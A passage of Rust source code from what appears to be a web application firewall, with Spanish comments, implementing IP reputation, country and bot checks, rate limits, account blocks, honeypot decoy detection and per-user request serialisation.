        let general = [rules::Kind::Probe, rules::Kind::Tool];
        let vague = |kind: &str| general.iter().any(|k| store::kind_name(*k) == kind);
        let known = clear(&seen.kind).then_some(seen);
        if let Some(seen) = known {
            (bite.kind, bite.rule) = (seen.kind.clone(), seen.rule.clone());
            bite.sample = seen.sample.clone();
        }
        if known.is_none_or(|s| vague(&s.kind)) {
            // a una IP bloqueada nadie la ha revisado: qué ataque es, sin que cuente para nada más
            let find = |allowed: &dyn Fn(&'static Rule) -> bool| {
                rules::inspect(r.uri, r.agent, allowed)
                    .or_else(|| rules::inspect_headers(r.headers?, allowed))
                    .or_else(|| rules::inspect_body(body?, false, allowed))
            };
            let usable = |rule: &Rule| !rule.strict && clear(&store::kind_name(rule.kind));
            let mut hit = find(&|rule| usable(rule) && !general.contains(&rule.kind));
            if hit.is_none() && known.is_none() {
                hit = find(&|rule| usable(rule));
            }
            if let Some(hit) = hit {
                (bite.kind, bite.rule) = (store::kind_name(hit.rule.kind), hit.rule.id.into());
                bite.sample = hit.sample;
            }
        }
        let tries = || goes(&own, &bite.kind, &bite.rule).0 >= store::Lured::Blocked;
        if !caught && !bait && (bite.kind.is_empty() || !tries()) {
            return None;
        }
        // detrás de una IP hay más gente: quien no ataca recibe un error común, y de lo suyo no se guarda nada
        let browser = r.headers.is_some_and(|h| h.contains_key("sec-fetch-mode"));
        bite.person = bite.kind.is_empty() && !bait && !sent && (browser || !bad(&bite.why));
        Some(bite)
    }

    /// ¿La app usa esa ruta? Solo se averigua de las que un señuelo podría imitar. Unas pocas no cuentan: hay sitios que
    /// contestan bien a lo que sea, también a quien los barre.
    fn uses(&self, app: &str, uri: &str) -> bool {
        const A_FEW: u64 = 5;
        let path = uri.split('?').next().unwrap_or("").to_lowercase();
        let maybe = || crate::templates::find(&path).is_some_and(|f| f.maybe);
        if crate::lures::api(&path).is_none() && !maybe() {
            return false;
        }
        let key = (app.to_string(), path);
        let mut known = lock(&self.served);
        if let Some((at, own)) = known.get(&key)
            && now().saturating_sub(*at) < HOUR
        {
            return *own;
        }
        let routes = self.stats().detail(app, now() - 30 * DAY).routes;
        let asked = route_of("GET", &key.1);
        let path = |route: &str| {
            route
                .split_once(' ')
                .map_or(String::new(), |(_, p)| p.to_lowercase())
        };
        let same = |route: &str| path(route) == path(&asked);
        let good = |r: &crate::stats::RouteCount| r.n.saturating_sub(r.bad + r.errors);
        let own = routes
            .iter()
            .filter(|(k, _)| same(k))
            .map(|(_, r)| good(r))
            .sum::<u64>()
            >= A_FEW;
        if known.len() > 1000 {
            known.clear();
        }
        known.insert(key, (now(), own));
        own
    }

    /// Lo que se supo al contestarle, si vale la pena contarlo en Ataques.
    pub fn sprung(&self, r: &Request, seen: &Seen, key: bool, new: bool) {
        let client = ip::client_net(r.ip);
        let rule = if key && seen.rule != rules::DECOY {
            rules::DECOY
        } else if new {
            rules::NOVEL
        } else {
            return;
        };
        let kind = rules::HONEYPOT;
        self.record(r, client, rule, kind, "path", "", Action::Denied);
    }

    /// Usó una llave que solo tiene quien se la llevó del honeypot: se bloquea, venga de donde venga.
    fn decoyed(&self, r: &Request, stop: bool, text: &str, part: &str) -> Option<Seen> {
        let visit = self.honeypot.key_in(text)?;
        let client = ip::client_net(r.ip);
        let shown = if r.app.private {
            String::new()
        } else {
            ip::show(&client)
        };
        self.honeypot.used(&visit, &r.app.id, &shown);
        let (rule, kind) = (rules::DECOY, rules::HONEYPOT);
        let action = action_of(Mode::Block.when(stop));
        self.record(r, client, rule, kind, part, "", action);
        if stop {
            self.ban(r, client, rule, kind, detail(r.uri, ""), false);
        }
        Some(Seen {
            kind: kind.into(),
            rule: rule.into(),
            ..Seen::plain("attack", stop)
        })
    }

    /// Le cuenta a Garita lo nuevo del honeypot, sin nada que diga de qué proyecto salió.
    pub fn teach(&self) {
        if !self.reputation.online() {
            return;
        }
        for (app, mut lesson) in self.honeypot.lessons(10) {
            let app = self.config.apps.iter().find(|a| a.id == app);
            if let Some(app) = app.filter(|a| self.lures(a)) {
                // una ruta que la app contesta es de la app: ni es nueva ni tiene por qué salir de aquí
                let route = route_of(&lesson.method, &lesson.path);
                let detail = self.stats().detail(&app.id, now() - 30 * DAY);
                let own = detail.routes.get(&route);
                if lesson.code.is_empty() && own.is_some_and(|r| r.n > r.bad + r.errors) {
                    continue;
                }
                honeypot::anonymous(&mut lesson, &app.hosts);
                self.reputation.teach(lesson);
            }
        }
    }

    /// ¿Este proyecto pregunta por la reputación?
    pub fn asks_reputation(&self, app: &str) -> bool {
        let store = self.store();
        let own = store.state.apps.get(app);
        let mode = own.and_then(|o| o.rules.get(rules::REPUTATION)).copied();
        mode.is_some_and(|m| m != Mode::Off)
    }

    /// Antes de `check`: averigua la fama de la IP, si el proyecto lo pide y no se sabe. La espera tiene tope.
    pub async fn weigh(&self, r: &Request<'_>) {
        if !self.asks_reputation(&r.app.id) {
            return;
        }
        let client = ip::client_net(r.ip);
        let skip = {
            let policy = self.policy(r);
            policy.project == Mode::Off
                || policy.route.off
                || policy.rule(rules::REPUTATION, rules::REPUTATION) == Mode::Off
                || self.is_friend(r, &client)
                || self.store().block_of(&client, &r.app.id).is_some()
        };
        if !skip {
            self.reputation.learn(client, reputation::WAIT).await;
        }
    }

    /// Qué pide la regla de reputación para esta IP: bloquear, rechazar o nada.
    fn ill_famed(&self, r: &Request, client: &IpNet, policy: &Policy) -> Option<(Mode, String)> {
        let mode = policy.rule(rules::REPUTATION, rules::REPUTATION);
        if mode == Mode::Off {
            return None;
        }
        let known = self.reputation.of(client)?;
        let (score, reports) = (usize::from(known.score), known.reports as usize);
        let over = |least, times| {
            score >= self.amount(&r.app.id, least) && reports >= self.amount(&r.app.id, times)
        };
        // el de bloquear solo vale en Bloquear
        let block = mode == Mode::Block && over(rules::BLOCK_SCORE, rules::BLOCK_REPORTS);
        if !block && !over(rules::DENY_SCORE, rules::DENY_REPORTS) {
            return None;
        }
        // los buscadores de verdad entran, los reporte quien los reporte
        if ["google", "bing"]
            .iter()
            .any(|id| self.lists.has(id, r.ip) == Some(true))
        {
            return None;
        }
        let act = if mode == Mode::Block && !block {
            Mode::Deny
        } else {
            mode
        };
        Some((act, format!("Puntaje {score}, {reports} reportes")))
    }

    /// Antes de leer el cuerpo: quién es (`enter`) y qué pide (`inspect`).
    pub fn check(&self, r: &Request) -> (Verdict, Seen) {
        let entered = self.enter(r);
        match entered.count {
            Some(count) => self.inspect(r, entered.seen, count),
            None => (entered.verdict, entered.seen),
        }
    }

    /// Quién es: acceso, bloqueos, de dónde viene y cuánto lleva.
    pub fn enter(&self, r: &Request) -> Entered {
        let mut count = None;
        let (verdict, seen) = self.door(r, &mut count);
        Entered {
            verdict,
            seen,
            count,
        }
    }

    /// Cuenta como contestada una que no llegó a `inspect`.
    pub fn cut(&self, app: &str, stopped: bool) {
        self.store().count(app, stopped, false);
    }

    fn door(&self, r: &Request, left: &mut Option<u32>) -> (Verdict, Seen) {
        let _meter = self.costs.start(&r.app.id, true);
        let policy = self.policy(r);
        let client = ip::client_net(r.ip);
        let app = &r.app.id;
        let pass = |tag| {
            self.store().count(app, false, false);
            (Verdict::Pass, Seen::plain(tag, false))
        };
        // la apagó alguien a mano: vale aunque el proyecto no esté bloqueando
        if policy.route.off {
            self.store().count(app, true, false);
            return (Verdict::Off, Seen::plain("off", true));
        }
        if policy.project == Mode::Off {
            return pass("clean");
        }
        let stop = policy.project.stops();
        // rechaza, o solo lo dice si el proyecto está en "solo registrar"
        let refuse = |verdict, tag| {
            self.store().count(app, stop, false);
            let verdict = if stop { verdict } else { Verdict::Pass };
            (verdict, Seen::plain(tag, stop))
        };
        // no puede entrar a esta ruta: un 403 o, si la ruta lo pide, también queda bloqueado
        let shut_out = || {
            let block = stop
                && policy.route.act(rules::ONLY) == Mode::Block
                && !self.is_friend(r, &client)
                && self.store().block_of(&client, app).is_none();
            if block {
                let id = rules::ONLY;
                self.from(r, client, id, id, "path", "", Mode::Block);
            }
            refuse(Verdict::Deny, "closed")
        };
        let trusted = self.is_trusted(&client, app);
        if trusted {
            self.store().saw(&client, app);
        }
        match policy.route.access {
            Access::Trusted
                if !trusted && !self.store().in_groups(&client, app, &policy.route.groups) =>
            {
                return shut_out();
            }
            _ => {}
        }
        if !trusted && !policy.route.customers.is_empty() {
            let own = r.session.account().and_then(|a| a.who.customer_id.as_ref());
            // si la app no contestó de quién es, decide lo mismo que en lo demás
            let unsure = r.session == Session::Unknown && !self.strict(r.app);
            if !unsure && own.is_none_or(|id| !policy.route.customers.contains(id)) {
                return shut_out();
            }
        }
        // una cuenta de confianza no abre las rutas que son solo de unos grupos
        if trusted || self.is_friend(r, &client) {
            return pass("trusted");
        }
        let blocked = self.store().block_of(&client, app).map(|block| {
            block.hits += 1;
            (block.kind == rules::FLOOD, block.until.is_none())
        });
        if let Some((flooding, forever)) = blocked {
            if stop && !forever {
                self.insisted(r, client, &policy);
            }
            let verdict = if flooding {
                Verdict::Slow
            } else {
                Verdict::Deny
            };
            return refuse(verdict, "blocked");
        }
        // a mano: vale aunque las reglas de cuentas estén apagadas
        let shut = self.shut_account(r, client, stop);
        if stop && let Some(seen) = shut {
            self.insisted(r, client, &policy);
            self.store().count(app, true, false);
            return (Verdict::Deny, seen);
        }
        if stop && r.session == Session::Unknown && self.strict(r.app) {
            self.store().count(app, true, false);
            let seen = Seen {
                rule: rules::UNSURE.into(),
                ..Seen::plain("closed", true)
            };
            return (Verdict::Unsure, seen);
        }
        // lo que se dice de ella si pasa sin más
        let mut seen = shut.unwrap_or_else(|| Seen::plain("clean", false));
        for id in timed(cost::ORIGIN, || self.lists.find(r.ip)) {
            let mode = policy.rule(id, id);
            if mode == Mode::Off {
                continue;
            }
            let act = mode.when(stop);
            let deny = act.stops();
            self.from(r, client, id, id, "ip", "", act);
            seen = Seen {
                tag: "origin".into(),
                kind: id.into(),
                rule: id.into(),
                stopped: deny,
                ..Seen::plain("origin", deny)
            };
            if deny {
                self.store().count(app, true, false);
                return (Verdict::Deny, seen);
            }
        }
        if let Some(cc) = timed(rules::COUNTRY, || self.shut_out(r, &policy)) {
            let act = policy.rule(rules::COUNTRY, rules::COUNTRY).when(stop);
            let deny = act.stops();
            self.from(r, client, rules::COUNTRY, rules::COUNTRY, "ip", &cc, act);
            seen = Seen {
                kind: rules::COUNTRY.into(),
                rule: rules::COUNTRY.into(),
                sample: cc,
                ..Seen::plain("origin", deny)
            };
            if deny {
                self.store().count(app, true, false);
                return (Verdict::Deny, seen);
            }
        }
        if let Some(name) = timed(rules::NETWORK, || self.shut_network(r, &policy)) {
            let act = policy.rule(rules::NETWORK, rules::NETWORK).when(stop);
            let deny = act.stops();
            self.from(r, client, rules::NETWORK, rules::NETWORK, "ip", &name, act);
            seen = Seen {
                kind: rules::NETWORK.into(),
                rule: rules::NETWORK.into(),
                sample: name,
                ..Seen::plain("origin", deny)
            };
            if deny {
                self.store().count(app, true, false);
                return (Verdict::Deny, seen);
            }
        }
        let fame = timed(rules::REPUTATION, || self.ill_famed(r, &client, &policy));
        if let Some((act, sample)) = fame {
            let (id, act) = (rules::REPUTATION, act.when(stop));
            let deny = act.stops();
            self.from(r, client, id, id, "ip", &sample, act);
            seen = Seen {
                kind: id.into(),
                rule: id.into(),
                sample,
                ..Seen::plain("origin", deny)
            };
            if deny {
                self.store().count(app, true, false);
                return (Verdict::Deny, seen);
            }
        }
        let bot = timed(bots::KIND, || {
            bots::find(r.agent, r.headers, r.ip, &self.lists)
        });
        if let Some(bot) = bot {
            let mode = policy.rule(bot.id, bots::KIND);
            if mode != Mode::Off {
                let act = mode.when(stop && bot.sure);
                let deny = act.stops();
                let sample = if r.app.private {
                    ""
                } else {
                    &clip(r.agent, 120)
                };
                self.from(r, client, bot.id, bots::KIND, "agent", sample, act);
                seen = Seen {
                    kind: bots::KIND.into(),
                    rule: bot.id.into(),
                    ..Seen::plain("origin", deny)
                };
                if deny {
                    self.store().count(app, true, false);
                    return (Verdict::Deny, seen);
                }
            }
        }
        let owner = owner_of(r, policy.flood_by);
        // de su cuenta, venga de donde venga, o de su IP
        let tally = |what: String| match &owner {
            Some((by, id)) => self.bump(format!("{what} by {by:?} {id}"), EVERYONE),
            None => self.bump(what, client),
        };
        if let Some((route, limit)) = &policy.route.limit
            && timed(rules::FLOOD, || tally(format!("{app} {route}"))) > *limit
        {
            if stop && policy.route.act("limit") == Mode::Block {
                return self.flooded(r, client, *limit, owner);
            }
            let sample = format!("Más de {limit} por minuto en {route}");
            let action = if stop {
                Action::Denied
            } else {
                Action::Monitored
            };
            self.record(r, client, rules::FLOOD, "flood", "path", &sample, action);
            return refuse(Verdict::Wait, "flood");
        }
        let flood = policy.rule(rules::FLOOD, rules::FLOOD);
        let cap = limits_of(r).requests;
        // lo de una cuenta sin límite se cuenta aparte: no le gasta el suyo a quien comparte su IP
        let counted = match cap {
            Cap::Never => format!("{app} free"),
            _ => app.clone(),
        };
        // lo que ven las reglas propias: siempre lo de la IP
        let count = timed(rules::FLOOD, || self.bump(counted, client));
        if flood != Mode::Off && cap != Cap::Never {
            let most = match cap {
                Cap::At(own) => own,
                _ => policy.flood,
            };
            // contando por cuenta, lo de las cuentas no le gasta el suyo a quien entra sin sesión por la misma IP
            let used = match policy.flood_by {
                Counted::Ip => count,
                _ => timed(rules::FLOOD, || tally(format!("{app} own"))),
            };
            if used > most {
                let act = flood.when(stop);
                if act == Mode::Block {
                    return self.flooded(r, client, most, owner);
                }
                if used == most + 1 {
                    let (part, detail) = match owner {
                        Some(_) => ("account", among_all(most)),
                        None => ("path", too_many(most)),
                    };
                    let action = action_of(act);
                    self.record(r, client, rules::FLOOD, "flood", part, &detail, action);
                }
                if act == Mode::Deny {
                    return refuse(Verdict::Wait, "flood");
                }
                // sigue: pasarse del límite no puede apagar lo demás
                seen = Seen::plain("flood", false);
            }
            // contando por cliente ya se sumó todo arriba
            let whole = owner.is_some_and(|(by, _)| {
                by == By::Customer
                    || r.session
                        .account()
                        .is_some_and(|a| a.who.customer_id.is_none())
            });
            if !whole && let Some(found) = self.crowded(r, client, cap, flood.when(stop)) {
                if found.stopped {
                    self.store().count(app, true, false);
                    let verdict = match flood {
                        Mode::Block => Verdict::Slow,
                        _ => Verdict::Wait,
                    };
                    return (verdict, found);
                }
                seen = found;
            }
        }
        let account = timed(rules::IDENTITY, || self.account(r, client, &policy, stop));
        if let Some((verdict, found)) = account {
            if verdict != Verdict::Pass {
                self.store().count(app, true, false);
                return (verdict, found);
            }
            seen = found;
        }
        let behaved = timed(rules::BEHAVIOR, || self.behaved(r, client, &policy, stop));
        if let Some(found) = behaved {
            if found.stopped {
                self.store().count(app, true, false);
                return (Verdict::Wait, found);
            }
            seen = found;
        }
        *left = Some(count);
        (Verdict::Pass, seen)
    }

    /// Qué pide: las reglas propias que no miran el cuerpo, la ruta, la consulta y los encabezados. `seen` y `count` son los
    /// de `enter`.
    pub fn inspect(&self, r: &Request, mut seen: Seen, count: u32) -> (Verdict, Seen) {
        let _meter = self.costs.start(&r.app.id, false);
        let policy = self.policy(r);
        let client = ip::client_net(r.ip);
        let app = &r.app.id;
        let stop = policy.project.stops();
        // las propias que no miran el cuerpo; en un sitio estático el cuerpo no llega: van todas
        let early = r.app.upstream.is_some().then_some(false);
        let custom = timed(rules::CUSTOM, || {
            self.custom(r, client, &policy, early, None, false, count)
        });
        if let Some(found) = custom {
            if found.stopped {
                self.store().count(app, true, true);
                return (Verdict::Deny, found);
            }
            seen = found;
        }
        let sent = r.headers.into_iter().flatten();
        let sent = sent.filter_map(|(_, v)| v.to_str().ok().map(|v| (v, "headers")));
        let decoyed = [(r.uri, "path")]
            .into_iter()
            .chain(sent)
            .find_map(|(text, part)| self.decoyed(r, stop, text, part));
        if let Some(found) = decoyed {
            self.store().count(app, stop, true);
            if stop {
                return (Verdict::Deny, found);
            }
            seen = found;
        }
        let wait = policy.waits(r.app);
        let look = |but: &str| {
            timed(rules::TRAP, || rules::trapped(r.uri, &policy.traps))
                .filter(|hit| policy.applies(hit.rule))
                .or_else(|| {
                    policy.strongest(policy.mode, &|rules| {
                        let now = |rule: &'static Rule| {
                            rule.id != but
                                && !(wait && rules::MAYBE.contains(&rule.id))
                                && rules(rule)
                        };
                        rules::inspect(r.uri, r.agent, &now)
                            .or_else(|| rules::inspect_headers(r.headers?, &now))
                    })
                })
        };
        let mut hit = (policy.mode != Mode::Off).then(|| look("")).flatten();
        // el honeypot no deja esperar la respuesta: por lo que la app ha contestado se sabe si es suya
        if (hit.as_ref())
            .is_some_and(|h| h.rule.id == rules::DEPLOY && self.serves(&r.app.id, h.rule))
        {
            hit = look(rules::DEPLOY);
        }
        // si además es un ataque manda su regla: una ruta del honeypot no evita que la IP quede bloqueada
        let stopped = (hit.as_ref()).is_some_and(|h| policy.act(policy.mode, h.rule).stops());
        if policy.mode != Mode::Off
            && !stopped
            && let Some(bait) = rules::within(r.uri, &policy.baits).cloned().or_else(|| {
                // la que se le pidió a una IA: la contesta el honeypot, no la app
                let asked = self.honeypot.answers(r.uri) && self.lures(r.app);
                asked.then(|| "/session/*".to_string())
            })
        {
            let act = Mode::Deny.when(policy.mode.stops());
            let (id, kind) = (rules::BAIT, rules::HONEYPOT);
            self.record(r, client, id, kind, "path", &bait, action_of(act));
            seen = Seen {
                kind: kind.into(),
                rule: id.into(),
                sample: bait.clone(),
                ..Seen::plain("attack", act.stops())
            };
            if act.stops() {
                self.store().count(app, true, true);
                return (Verdict::Deny, seen);
            }
        }
        if let Some(hit) = hit {
            return self.caught(r, client, policy.mode, &policy, hit, false);
        }
        self.store().count(app, false, seen.tag == "attack");
        (Verdict::Pass, seen)
    }

    /// La red neuronal: ¿lo que alguien lleva en esta hora se sale de lo normal del proyecto?
    fn behaved(&self, r: &Request, client: IpNet, policy: &Policy, stop: bool) -> Option<Seen> {
        let id = rules::BEHAVIOR;
        let mode = policy.rule(id, id);
        // el permiso de CORS llega sin la sesión: se contaría a la IP
        if mode == Mode::Off || r.method == "OPTIONS" {
            return None;
        }
        // antes del candado: nunca dos a la vez
        let least = |id: &str| self.amount(&r.app.id, id) as u32;
        let deny = mode.when(stop).stops();
        let visit = behavior::Visit {
            app: &r.app.id,
            private: r.app.private,
            ip: &ip::show(&client),
            who: r.session.account().map(|a| &*a.who),
            uri: r.uri,
            log: least(id),
            deny: deny.then(|| least(rules::BEHAVIOR_DENY)),
            ram: least(rules::BEHAVIOR_RAM),
        };
        let odd = self.behavior().visit(&visit, now())?;
        let fine = {
            let store = self.store();
            let own = store.state.apps.get(&r.app.id);
            own.is_some_and(|o| o.normal.contains(&odd.of))
        };
        if fine {
            return None;
        }
        let sample = neural::told(odd.score, &odd.why, odd.grouped);
        if odd.first {
            let action = if odd.deny {
                Action::Denied
            } else {
                Action::Monitored
            };
            self.record(r, client, id, id, "path", &sample, action);
        }
        // lo que solo se registra es una visita normal
        let tag = if odd.deny { "flood" } else { "origin" };
        Some(Seen {
            kind: id.into(),
            rule: id.into(),
            sample,
            ..Seen::plain(tag, odd.deny)
        })
    }

    /// La cuenta que alguien bloqueó desde el panel, por usuario o por cliente. Si así se pidió, también cae su IP.
    fn shut_account(&self, r: &Request, client: IpNet, stop: bool) -> Option<Seen> {
        let account = r.session.account()?;
        let app = &r.app.id;
        let block = {
            let mut store = self.store();
            let block = store.account_block(app, &account.who)?;
            // cayó por una IP que usó, y la app pidió no bloquearla sola
            if !block.nets.is_empty() && account.limits.attacks == Cap::Never {
                return None;
            }
            block.hits += 1;
            block.clone()
        };
        let name = block.name.as_ref().unwrap_or(&block.id);
        let sample = if r.app.private { "" } else { name };
        let id = rules::ACCOUNT;
        if stop && block.ips {
            let (action, kind) = (Action::Blocked, rules::IDENTITY);
            self.record(r, client, id, kind, "account", sample, action);
            let at = now();
            // un día: detrás de una IP hay más gente, y si la cuenta vuelve se bloquea otra vez
            let until = block.until.map_or(at + DAY, |u| u.min(at + DAY));
            self.store().block(Block {
                net: client,
                rule: id.into(),
                kind: rules::IDENTITY.into(),
                app: app.clone(),
                scope: Some(app.clone()),
                detail: format!("Cuenta bloqueada: {name}"),
                at,
                until: Some(until),
                hits: 0,
                account: Some(AccountBlock::key(block.by, &block.id)),
            });
        } else {
            let act = Mode::Deny.when(stop);
            self.from(r, client, id, rules::IDENTITY, "account", sample, act);
        }
        Some(Seen {
            kind: rules::IDENTITY.into(),
            rule: id.into(),
            sample: sample.into(),
            ..Seen::plain("closed", stop)
        })
    }

    /// Las reglas que necesitan saber de quién es la sesión. Se queda con la primera que rechace.
    fn account(
        &self,
        r: &Request,
        client: IpNet,
        policy: &Policy,
        stop: bool,
    ) -> Option<(Verdict, Seen)> {
        let kind = rules::IDENTITY;
        let on = |id: &str| {
            let mode = policy.rule(id, kind);
            (mode != Mode::Off).then_some(mode.when(stop))
        };
        let said = |id: &str, tag, sample: &str, deny| Seen {
            kind: kind.into(),
            rule: id.into(),
            sample: if r.app.private { "" } else { sample }.into(),
            ..Seen::plain(tag, deny)
        };
        let account = match &r.session {
            Session::Valid(account) => account,
            Session::Invalid => {
                let id = rules::TOKENS;
                let act = on(id)?;
                let most = self.amount(&r.app.id, id);
                if !timed(id, || self.many_tokens(r, client, most, act == Mode::Deny)) {
                    return None;
                }
                let detail = format!("{most} tokens que no abren sesión en 5 minutos");
                self.from(r, client, id, kind, "account", &detail, act);
                if !act.stops() {
                    return Some((Verdict::Pass, said(id, "flood", &detail, false)));
                }
                return Some((Verdict::Deny, said(id, "flood", &detail, true)));
            }
            _ => return None,
        };
        let mut seen = None;
        let id = rules::IDENTITY;
        if let Some(act) = on(id) {
            let deny = act.stops();
            if let Some(reason) = &account.block {
                let found = said(id, "closed", reason, deny);
                self.from(r, client, id, kind, "account", &found.sample, act);
                if deny {
                    return Some((Verdict::Deny, found));
                }
                seen = Some((Verdict::Pass, found));
            }
            // la misma cuenta para todas sus IP
            if let Some(limit) = account.limit {
                let everyone = IpNet::from(IpAddr::from([0, 0, 0, 0]));
                let count = self.bump(format!("{} {}", r.app.id, account.key()), everyone);
                if count > limit {
                    let sample = format!("Más de {limit} por minuto en la cuenta");
                    if act == Mode::Block {
                        self.from(r, client, id, kind, "account", &sample, act);
                    } else if count == limit + 1 {
                        self.record(r, client, id, kind, "account", &sample, action_of(act));
                    }
                    let found = said(id, "flood", &sample, deny);
                    if deny {
                        return Some((Verdict::Wait, found));
                    }
                    seen = Some((Verdict::Pass, found));
                }
            }
        }
        let high = timed(rules::RISK, || account.who.risk.as_deref() == Some("high"));
        let mut odd = vec![];
        if high && let Some(act) = on(rules::RISK) {
            odd.push((rules::RISK, act, account.who.risk_reasons.join(", ")));
        }
        let (ips, countries) = (on(rules::IPS), on(rules::COUNTRIES));
        if (ips.is_some() || countries.is_some())
            && let Some(user) = &account.who.user_id
        {
            let (most, far, seats, away) = timed(cost::PLACES, || {
                let hidden = !self.lists.find(r.ip).is_empty();
                let place = (!hidden).then(|| self.geo.find(r.ip)).flatten();
                let cc = place.map(|p| p.cc).unwrap_or_default();
                let most = self.amount(&r.app.id, rules::IPS);
                let far = self.amount(&r.app.id, rules::COUNTRIES);
                let (seats, away) = self.seats(&r.app.id, client, user, cc, most);
                (most, far, seats, away)
            });
            if let Some(act) = countries
                && away.len() >= far
            {
                odd.push((rules::COUNTRIES, act, away.join(", ")));
            }
            if let Some(act) = ips
                && seats > most
            {
                odd.push((rules::IPS, act, format!("Más de {most} IP en una hora")));
            }
        }
        for (id, act, sample) in odd {
            let deny = act.stops();
            let found = said(id, "closed", &clip(&sample, 120), deny);
            self.from(r, client, id, kind, "account", &found.sample, act);
            if deny {
                return Some((Verdict::Deny, found));
            }
            seen = Some((Verdict::Pass, found));
        }
        // lo que solo se registra es una visita normal, no algo malo
        seen.map(|(verdict, found)| {
            let tag = "origin".into();
            (verdict, Seen { tag, ..found })
        })
    }

    /// Justo antes de pasarla a la app: ¿hay otra en curso del mismo usuario o cliente (`Turns`), desde donde sea? Solo
    /// cuenta lo que cambia datos. También para los de confianza: esto pone orden, no desconfía de nadie.
    pub fn turn(self: &Arc<Self>, r: &Request) -> Result<Option<Turn>, (Verdict, Seen)> {
        let _meter = self.costs.start(&r.app.id, false);
        timed(rules::RACE, || self.take_turn(r))
    }

    /// Al que sigue (`handoff.rs`) se le dejan los turnos: lo que está en curso lo termina este, y mientras tanto no
    /// puede entrar otra. Los que este suelte ya no los ve: vencen solos.
    pub fn leave_turns(&self) -> std::io::Result<()> {
        let turns: Vec<_> = lock(&self.memory).turns.clone().into_iter().collect();
        store::replace(
            &self.config.data_dir.join(TURNS),
            &serde_json::to_vec(&turns)?,
        )
    }

    fn take_turn(self: &Arc<Self>, r: &Request) -> Result<Option<Turn>, (Verdict, Seen)> {
        if ["GET", "HEAD", "OPTIONS"].contains(&r.method) {
            return Ok(None);
        }
        let Some(account) = r.session.account() else {
            return Ok(None);
        };
        let policy = self.policy(r);
        // nunca en todas: solo en las rutas que alguien eligió
        let parallel = account.limits.parallel;
        let mode = if policy.route.single && !(policy.route.parallel && parallel) {
            policy.rule(rules::RACE, rules::IDENTITY)
        } else {
            Mode::Off
        };
        if [policy.project, mode].contains(&Mode::Off) {
            return Ok(None);
        }
        let turns = {
            let store = self.store();
            let own = store.state.apps.get(&r.app.id);
            own.map(|o| o.turns).unwrap_or_default()
        };
        // sin cliente no hay a quién más juntar
        let owner = match (turns.by, &account.who.customer_id, &account.who.user_id) {
            (Reach::Customer, Some(id), _) => format!("customer {id}"),
            (_, _, Some(id)) => format!("user {id}"),
            _ => return Ok(None),
        };
        let route = route_of(r.method, r.uri);
        let place = if turns.shared {
            String::new()
        } else {
            let route = route.to_ascii_lowercase();
            route.trim_end_matches('/').to_string()
        };
        let key = (r.app.id.clone(), owner, place);
        let at = now();
        let busy = {
            let mut memory = lock(&self.memory);
            match memory.turns.get(&key).filter(|h| h.until > at) {
                Some(held) => held.clone(),
                None => {
                    let id = crate::random::<8>();
                    let held = Held {
                        id: id.clone(),
                        since: at,
                        until: at + u64::from(Turns::MOST) * 1000,
                        route,
                        ip: r.ip,
                    };
                    memory.turns.insert(key.clone(), held);
                    return Ok(Some(Turn {
                        engine: self.clone(),
                        key,
                        id,
                        // una integración manda la siguiente apenas le responden
                        linger: if parallel {
                            0
                        } else {
                            u64::from(turns.linger) * 1000
                        },
                    }));
                }
            }
        };
        let act = mode.when(policy.project.stops());
        let deny = act.stops();
        let (id, kind) = (rules::RACE, rules::IDENTITY);
        // cuál la tenía ocupada: un doble toque es la misma ruta; dos cosas distintas, no
        let mut sample = format!(
            "{} · {} s",
            clip(&busy.route, 120),
            (at - busy.since) / 1000
        );
        if !r.app.private {
            sample.push_str(&format!(" · {}", busy.ip));
        }
        self.from(r, ip::client_net(r.ip), id, kind, "account", &sample, act);
        if deny {
            let mut store = self.store();
            let hour = store.state.traffic.entry(now() / HOUR).or_default();
            hour.entry(r.app.id.clone()).or_default().stopped += 1;
        }
        let verdict = if deny { Verdict::Busy } else { Verdict::Pass };
        let tag = if deny { "flood" } else { "origin" };
        Err((
            verdict,
            Seen {
                kind: kind.into(),
                rule: id.into(),
                ..Seen::plain(tag, deny)
            },
        ))
    }

    /// ¿Ya juntó demasiados tokens rechazados (`count_tokens`)? Sin `keep` empieza de nuevo: solo se dice una vez.
    fn many_tokens(&self, r: &Request, client: IpNet, most: usize, keep: bool) -> bool {
        // quien llega con su cookie desde esa misma IP no está probando nada
        if credential(r).is_none() {
            return false;
        }
        let mut memory = lock(&self.memory);
        let key = (r.app.id.clone(), client);
        let many = (memory.tokens.get(&key))
            .is_some_and(|(since, t)| now() - since <= WANDER_WINDOW && t.len() >= most);
        if many && !keep {
            memory.tokens.remove(&key);
        }
        many
    }

    /// Un token de `Authorization` que no abre sesión y que la app también rechazó. No cuentan la cookie, que muchas apps
    /// cambian en cada respuesta, ni la dirección; tampoco el que la app aceptó: el de un webhook es de otro y es válido.
    fn count_tokens(&self, r: &Request, status: u16) {
        if !matches!(r.session, Session::Invalid) || ![401, 403].contains(&status) {
            return;
        }
        let Some(token) = credential(r) else { return };
        let most = self.amount(&r.app.id, rules::TOKENS);
        let mut hash = std::hash::DefaultHasher::new();
        token.hash(&mut hash);
        let mut memory = lock(&self.memory);
        let key = (r.app.id.clone(), ip::client_net(r.ip));
        let (since, tokens) = memory.tokens.entry(key).or_default();
        if now() - *since > WANDER_WINDOW {
            (*since, *tokens) = (now(), HashSet::new());
        }
        if tokens.len() < most {
            tokens.insert(hash.finish());
        }
    }

    /// Desde cuántas IP se usó esta cuenta en la última hora y en qué países, con el de ahora al final. Sin saber el de
    /// ahora no hay países que comparar.
    fn seats(
        &self,
        app: &str,
        client: IpNet,
        user: &str,
        cc: String,
        most: usize,
    ) -> (usize, Vec<String>) {
        let mut memory = lock(&self.memory);
        let key = (app.to_string(), user.to_string());
        let seats = memory.places.entry(key).or_default();
        let at = now();
        seats.retain(|s| at - s.last <= HOUR && s.net != client);
        let mut countries = vec![];
        if !cc.is_empty() {
            for s in seats.iter().filter(|s| !s.cc.is_empty() && s.cc != cc) {
                if !countries.contains(&s.cc) {
                    countries.push(s.cc.clone());
                }
            }
            countries.push(cc.clone());
        }
        if seats.len() > SEATS.max(most) {
            seats.remove(0);
        }
        seats.push(Seat {
            net: client,
            cc,
            last: at,
        });
        (seats.len(), countries)
    }

    /// El país, si no puede entrar. De una IP sin país no se sabe: pasa.
    fn shut_out(&self, r: &Request, policy: &Policy) -> Option<String> {
        if policy.countries.is_empty() || policy.rule(rules::COUNTRY, rules::COUNTRY) == Mode::Off {
            return None;
        }
        let cc = self.geo.find(r.ip)?.cc;
        (!cc.is_empty() && policy.countries.contains(&cc) != policy.countries_only).then_some(cc)
    }

